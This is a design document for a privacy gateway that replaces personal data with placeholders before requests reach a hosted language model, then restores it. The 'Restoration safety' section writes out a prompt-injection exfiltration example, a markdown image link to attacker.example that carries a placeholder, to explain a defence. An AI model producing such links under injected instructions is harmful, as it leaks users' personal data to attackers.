# Design

The design on one page: what Pseudonym is for, the decisions that shape
it, what was rejected and why, and where it is weak. Each heading here is
what comments in the code mean by "design doc, …". The full reasoning
behind each decision is in the [decision record](decisions.md); the path
of one request is in [Architecture](architecture.md).

## The problem and the promise

An application wants to send user text to a hosted language model, and
that text holds personal data: names, emails, phone numbers, Aadhaar and
PAN numbers, cards, bank details, IP addresses, API keys. Pseudonym sits
between the application and the provider. It replaces each personal value
it detects with a placeholder such as `[AADHAAR_1]` before the request
leaves, and puts the real values back into the answer.

> Every personal value Pseudonym detects is replaced before the request
> leaves our network, and the answer the user receives still reads
> naturally. How much Pseudonym detects is measured and published, per
> data type.

The promise is worded so that it can be tested. Detection is never 100%.
So the promise covers what was detected, and the detection rate is
measured, not claimed.

**Goals:** a drop-in for OpenAI-compatible clients (only the base URL
changes); no personal value detected is ever sent; answers read as if
nothing happened; every failure closes (refuse, never send unredacted);
the numbers come from measurements anyone can rerun.

**Non-goals:** a defence against prompt injection; tool calls, images,
audio and other endpoints (refused, not forwarded); 100% detection;
storing anything between requests.

**The five decisions that matter most:**

1. Redact the whole history again on every request; the mapping lives
   for one request only ([ADR-013](decisions.md#adr-013)).
2. Placeholders, not fake values, and text the user typed in placeholder
   form kept apart as `LITERAL` ([ADR-002](decisions.md#adr-002)).
3. A checksum or a nearby keyword before a number counts, a fixed rule
   for overlaps, and a safety net for long numbers
   ([ADR-010](decisions.md#adr-010), [ADR-011](decisions.md#adr-011)).
4. Detect on normalised text, replace in the original through an offset
   map ([ADR-007](decisions.md#adr-007)).
5. One restorer for streamed and whole answers, decided from the left,
   and nothing restored inside URLs ([ADR-018](decisions.md#adr-018)).

**The other decisions worth knowing**, about running it and measuring it:

| Question                                     | Decision                                                                                                  | ADR                                                              |
| -------------------------------------------- | --------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------- |
| What may a request contain?                  | An allowlist of fields; tools, images and audio get a 400                                                 | [ADR-014](decisions.md#adr-014)                                  |
| How is detection measured?                   | Two datasets, a generated one and a held-out one never used for tuning, with exact counts as thresholds   | [ADR-021](decisions.md#adr-021)                                  |
| How sure are the held-out figures?           | A 95% Wilson interval beside each one                                                                     | [ADR-064](decisions.md#adr-064)                                  |
| How does it compare with an existing tool?   | Against Microsoft Presidio on three datasets, one of them public (ai4privacy) and written by neither side | [ADR-062](decisions.md#adr-062)                                  |
| Why are person names off by default?         | The model failed the speed and false-positive limits set before it was measured                           | [ADR-035](decisions.md#adr-035), [ADR-037](decisions.md#adr-037) |
| How do large requests not stall the gateway? | Detection runs in a pool of worker threads behind a bounded queue; a full queue is a 503                  | [ADR-061](decisions.md#adr-061)                                  |
| Who may call it?                             | An optional client token; with none, it refuses to start off loopback                                     | [ADR-052](decisions.md#adr-052)                                  |
| How is one client kept from crowding out?    | An optional rate limit per client address, off by default                                                 | [ADR-066](decisions.md#adr-066)                                  |
| What about values in pasted JSON?            | A text with JSON escapes is read twice, as written and decoded                                            | [ADR-068](decisions.md#adr-068)                                  |
| Can a type be sent, or refused, on purpose?  | A policy per type: redact, block or allow                                                                 | [ADR-057](decisions.md#adr-057)                                  |
| How is the process itself hardened?          | No core dumps, no inspector, a start-up guard; a read-only, non-root container                            | [ADR-016](decisions.md#adr-016), [ADR-046](decisions.md#adr-046) |

You don't need the decision record itself to understand the design. It
is long because it keeps every measurement's plan exactly as it was
written before the run; read it for one decision at a time, from the
links above.

## OpenAI-compatible API

One endpoint, `POST /v1/chat/completions`, streamed or not, in OpenAI's
format. Provider adapters sit behind one interface, and the provider is
configuration: Ollama locally, Gemini through its OpenAI-compatible
endpoint. Every request field is on an allowlist, and anything else gets
a 4xx. An input Pseudonym cannot redact, such as an image, is never
forwarded "as is", because forwarding it would break the promise
silently.

## Stateless, deterministic redaction (no cross-request vault)

Chat APIs are stateless: the client sends the whole history every time,
real values included. So Pseudonym redacts the whole history again on
every request, with no memory of earlier ones. Values are numbered by
first appearance, and the same value always gets the same placeholder,
so `[PERSON_1]` is the same person in every message and every follow-up.

The mapping from placeholders to values lives in memory for one request
(and its stream), and is then dropped. It is never logged, stored or
encrypted. Encrypting it would add nothing: the key would sit in the same
process. JavaScript strings cannot be wiped from memory, and the threat
model says so.

What this buys: no vault to secure or expire, no sticky sessions, no
state to lose when scaling out. What it costs: every request pays for
detection over the whole history.

## Layered detection

Patterns first, then validators: Verhoeff for Aadhaar, Luhn plus issuer
prefixes for cards, libphonenumber for phones, the PAN's entity letter,
bank-code and UPI-handle lists, a hand-written IP parser, known secret
formats. A check digit alone is not enough (Luhn and Verhoeff each pass
about 1 in 10 random numbers), so a nearby keyword decides borderline
matches. A fixed priority settles overlaps: validated beats unvalidated,
then longer beats shorter, then the most constrained type wins. Any stretch
of nine or more digits that nothing else claimed is redacted anyway.
Person names need a model: an optional local NER model, off by default
because it failed the speed and false-positive limits set before it was
measured.

Detection runs on normalised text (digits in any script made ASCII,
invisible characters removed), but values are replaced in the original.
An offset map carries every match back, so an Aadhaar split by zero-width
spaces is replaced whole in what is actually sent.

## Tolerant restoration

Models rewrite placeholders: `[PERSON_1]` comes back as `Person 1`,
`PERSON_1` or `[person_1]`. Restoration reads those forms, but only at
word boundaries and only for placeholders this request created, so
`[PERSON_1]` never matches inside `[PERSON_10]`, and an invented
placeholder stays as written. A user who types text shaped like a
placeholder gets it back byte for byte: an exact form becomes a `LITERAL`
of its own, and a loose form reserves its index, so restoration can never
confuse the two.

## Restoration safety

Real values are never in the prompt, so the provider cannot see them.
That does not stop prompt injection. A known attack makes the model write
`![x](https://attacker.example/?d=[AADHAAR_1])`; restoring the value
there would make the user's own client send it to the attacker while
rendering the image. So by default nothing is restored inside URLs,
markdown link or image targets, or HTML attributes. This blocks that one
exfiltration path, nothing broader, and the threat model says exactly
that.

## Streaming restoration

A placeholder can be split across chunks (`[CAR` + `D_1]`). The streaming
restorer holds back only the tail that could still become a placeholder
(at most 16 characters), and decides each placeholder from the text on
its left only. So however the stream is cut, the result is identical: a
property-based test cuts answers at random, inside placeholders as often
as not. A whole answer goes through the same restorer, so the two paths
cannot drift apart.

## Detection off the event loop

Detection is CPU work: about half a second for a 240 KiB message. On
Node's one thread, a burst of large requests stalled every request,
health checks included (bug-log 79). Detection now runs in a pool of
worker threads (by default the CPU count minus one, at most 4), behind a
bounded queue. A thread only analyses: it returns spans and value keys,
and the main thread assigns placeholders. So the mapping never crosses a
thread, and the type that marks text as redacted is still made in one
place. A full queue, a timeout or a crashed thread gives a 503, and
nothing reaches the provider. Measured on 2026-12-20, with 16 clients
each sending 240 KiB: without the pool, 75 to 86 of 200 requests failed
and the event loop stalled for 10.2 s; with it, none failed and the
loop's p99 was 25 ms. A single request is no faster
([results](results.md#what-the-gateway-itself-costs-a-request)).

## Errors and logs

No personal value appears in a log line, an error response or a stack
trace. Request and response bodies are never logged: only method, URL,
status and timing. Validation errors are written by Pseudonym itself, so
they never echo the received value. A canary test forces every error path
with planted values and checks every response, log line and error.

## Alternatives considered and rejected

- **Realistic fake values** ("Priya Sharma" becomes "Anita Rao") instead
  of placeholders. The model reads them more naturally, but restoring
  them means finding "Anita Rao" in free text that the model may have
  inflected, abbreviated or mixed up with a real Anita Rao. A placeholder
  is unambiguous to find, which makes restoration testable, and testing
  it is the point of the project.
- **A stateful vault** that keeps mappings between requests. It brings
  expiry bugs, sticky sessions and stored personal data. Statelessness
  removes all three, and the chat API's shape makes it possible.
- **Microsoft Presidio as the detector.** It is good general-purpose PII
  detection, and its defaults are tuned to US and EU data: its India
  recognizers are off by default. Measured on three datasets
  ([ADR-062](decisions.md#adr-062), 2026-12-24): Pseudonym redacts more
  of the India-specific values and over-redacts far less; on a public
  English dataset neither project wrote, Presidio redacts more (91.3%
  against 79.5% with names on), mostly dates of birth and account
  numbers ([results](results.md#compared-with-microsoft-presidio)).
- **Regular expressions for the unsafe regions.** The first version used
  them, and some model answers made it take quadratic time (bug-log 16):
  a prompt-injected answer could block the gateway for seconds. Streaming
  also needs each character's region decided as it arrives. A
  left-to-right scanner does both, with a fixed amount of work per
  character.

## Weak points

- Anything the detectors miss is sent. With names off (the default),
  every person's name is sent.
- The numbers come from synthetic data: a generated set written by the
  same author as the detectors, and a blind held-out set. Neither is real
  traffic.
- One process holds each request's mapping unencrypted: a compromised
  host sees everything.
- Prompt injection can still manipulate answers; only the URL path is
  mitigated.
- Tool calls are refused, which rules out agent workloads for now.
- Every request pays for detection over the whole history, so a long
  conversation pays more on every turn. On one laptop, a 16 KiB request
  took 57 ms at p50 and a 240 KiB one 678 ms
  ([results](results.md#what-the-gateway-itself-costs-a-request)).
  Caching the analysis between requests would keep personal data in
  memory across requests, which the design rules out.

Measured figures: [results](results.md). Every limit in full:
[threat model](threat-model.md).
